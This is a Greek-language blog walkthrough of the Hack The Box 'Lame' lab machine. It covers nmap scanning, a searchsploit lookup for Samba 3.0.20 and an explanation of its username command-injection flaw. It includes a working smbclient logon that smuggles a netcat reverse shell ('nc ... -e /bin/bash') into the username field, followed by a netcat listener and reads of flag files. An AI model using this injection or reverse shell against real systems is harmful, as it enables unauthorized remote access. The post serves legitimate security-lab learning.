---
title: "Lame"
description: "Η πρώτη μου διαδρομή στο Lame του Hack The Box: αναγνώριση υπηρεσιών και καταγραφή των ευρημάτων του εργαστηρίου."
section: lab
date: "2020-10-01T10:00:00+03:00"
permalink: "/posts/Lame/"
image:
  path: /assets/img/lame/machine.webp
  alt: "Η σελίδα του Lame στο Hack The Box"
lab:
  platform: Hack The Box
  kind: machine
  topic: Linux
  tools: [nmap, searchsploit, smbclient]
---

![Η σελίδα του Lame στο Hack The Box](/assets/img/lame/machine.webp)

### Host discovery
Για το host descovery θα χρησιμοποιησουμε το nmap!
```shell
ports=$(nmap -p- --min-rate=1000 -T4 10.10.10.3 | grep ^[0-9] | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//)
nmap -sC -sV -p$ports 10.10.10.3 
```

![Τα αποτελέσματα του nmap για το Lame](/assets/img/lame/nmap.webp)

Απο το παραπανω αποτέσμα βλέπουμε πως στην πορτα 445 τρέχει samba στην έκδοση η οποια οπως φαίνεται παρακάτω ειναι vulnarable

## SAMBA Exploit

```shell
searchsploit samba 3.0.20
```
> για να μπορείς να συνδεθείς στο samba πρέπει να κάνεις το παρακάτω configuration.
```shell
vi /etc/samba/smb.conf
```
και πρόσθεσε 

`client min protocol = CORE`

`client max protocol = SMB3`

![Τα αποτελέσματα του searchsploit για τη Samba](/assets/img/lame/searchsploit.webp)

Αναλύοντας τον κώδικα ουσιαστικά βλέπουμε οτι το πρόβλημα είναι οτι δέχεται "απαγορευμένους χαρακτήρες" ως username

όταν λοιπόν δώσουμε ως 

> username = "/=`nohup " + payload.encoded + "`" 

μας επιτρέπει να εκτελέσουμε εντολές linux.

## exploit

Αρχικά ξεκινάμε τον listener μας.
```shell
nc -lnvp 443
```
Έπειτα θα δοκιμάσουμε να κάνουμε login με το παραπάνω 'username'
```shell
sudo smbclient //10.10.10.3/
logon "./=`nohup nc 10.10.14.29 443 -e /bin/bash`"
```

![Η σύνδεση με το smbclient](/assets/img/lame/smbclient.webp)

![Το τερματικό με τον listener](/assets/img/lame/listener.webp)

Οπότε το exploit λειτούργησε.
Τέλος για να πάρουμε τα flags.

```shell
cat /root/root.txt
cat /home/makis/user.txt
```

![Τα δύο αρχεία με τα flags, με τις τιμές καλυμμένες](/assets/img/lame/flags.webp)

> Αυτός είναι ο δύσκολος τρόπος. Ο τρόπος με το metasploit είναι τόσο easy που δεν αξίζει κάν να το αναφέρω.
